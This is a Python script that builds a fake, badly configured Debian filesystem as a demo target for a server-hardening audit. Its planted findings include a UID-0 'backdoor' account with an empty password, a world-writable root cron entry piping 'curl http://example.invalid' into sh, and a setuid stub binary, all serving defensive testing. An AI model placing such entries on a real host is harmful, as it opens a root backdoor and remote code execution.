#!/usr/bin/env python3
"""
Build a small fake filesystem that looks like a badly configured Debian server,
so the audit can be demonstrated without touching a real host.

    python3 examples/build_demo_target.py /tmp/demo-root
    python3 hardening.py --root /tmp/demo-root --no-commands --markdown report.md
"""

import os
import sys


def write(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(text)
    os.chmod(path, mode)


def build(base):
    write(os.path.join(base, "etc/os-release"), 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\n')
    write(os.path.join(base, "proc/sys/kernel/osrelease"), "6.1.0-18-amd64\n")
    write(os.path.join(base, "etc/ssh/sshd_config"), "\n".join([
        "Port 22",
        "PermitRootLogin yes",
        "PasswordAuthentication yes",
        "PermitEmptyPasswords no",
        "MaxAuthTries 6",
        "X11Forwarding yes",
        "Include /etc/ssh/sshd_config.d/*.conf",
    ]) + "\n")
    write(os.path.join(base, "etc/ssh/sshd_config.d/50-cloud.conf"), "ClientAliveInterval 0\n")
    write(os.path.join(base, "etc/passwd"), "\n".join([
        "root:x:0:0:root:/root:/bin/bash",
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
        "sync:x:4:65534:sync:/bin:/bin/sync",
        "backdoor:x:0:0:backdoor:/root:/bin/bash",
        "deploy:x:1000:1000:deploy:/home/deploy:/bin/bash",
        "svc:x:999:999:service:/var/lib/svc:/usr/sbin/nologin",
    ]) + "\n")
    write(os.path.join(base, "etc/shadow"), "\n".join([
        "root:$6$hash:19000:0:99999:7:::",
        "daemon:*:19000:0:99999:7:::",
        "sync:*:19000:0:99999:7:::",
        "backdoor::19000:0:99999:7:::",
        "deploy:$6$hash2:19000:0:365:7:30::",
        "svc:!:19000:0:99999:7:::",
    ]) + "\n", 0o640)
    write(os.path.join(base, "etc/group"), "root:x:0:\nsudo:x:27:deploy\n", 0o644)
    write(os.path.join(base, "etc/gshadow"), "root:*::\n", 0o640)
    write(os.path.join(base, "etc/login.defs"), "PASS_MAX_DAYS\t99999\nPASS_MIN_LEN\t5\n")
    write(os.path.join(base, "etc/sudoers"), "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n"
          "%sudo ALL=(ALL:ALL) ALL\nbackup ALL=(ALL) NOPASSWD: /usr/bin/rsync\n", 0o440)
    write(os.path.join(base, "etc/crontab"), "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    write(os.path.join(base, "etc/cron.d/backdoor"), "* * * * * root curl http://example.invalid | sh\n", 0o666)
    os.makedirs(os.path.join(base, "root"), exist_ok=True)
    os.chmod(os.path.join(base, "root"), 0o755)

    write(os.path.join(base, "proc/net/tcp"), "\n".join([
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
        "   0: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 100 1",
        "   1: 00000000:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 200 1",
        "   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 300 1",
    ]) + "\n")
    write(os.path.join(base, "proc/net/tcp6"), "  sl  local_address rem_address   st\n")

    write(os.path.join(base, "proc/sys/kernel/randomize_va_space"), "2\n")
    write(os.path.join(base, "proc/sys/kernel/dmesg_restrict"), "0\n")
    write(os.path.join(base, "proc/sys/kernel/kptr_restrict"), "0\n")
    for key, value in (
        ("net/ipv4/conf/all/rp_filter", "1"),
        ("net/ipv4/conf/all/accept_redirects", "1"),
        ("net/ipv4/conf/all/send_redirects", "0"),
        ("net/ipv4/conf/all/accept_source_route", "0"),
        ("net/ipv4/tcp_syncookies", "1"),
        ("net/ipv4/ip_forward", "0"),
    ):
        write(os.path.join(base, "proc/sys", key), value + "\n")
    for key in ("hardlinks", "symlinks"):
        write(os.path.join(base, "proc/sys/fs/protected_" + key), "0\n")

    write(os.path.join(base, "var/log/auth.log"), "log line\n")
    os.makedirs(os.path.join(base, "var/log/journal"), exist_ok=True)
    write(os.path.join(base, "var/lib/dpkg/status"),
          "Package: openssh-server\nStatus: install ok installed\n\nPackage: telnetd\nStatus: install ok installed\n\n")

    os.makedirs(os.path.join(base, "tmp"), exist_ok=True)
    evil = os.path.join(base, "tmp/evil")
    with open(evil, "wb") as handle:
        handle.write(b"\x7fELF")
    os.chmod(evil, 0o4755)
    print("demo target written to %s" % base)


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "/tmp/demo-root"
    build(target)
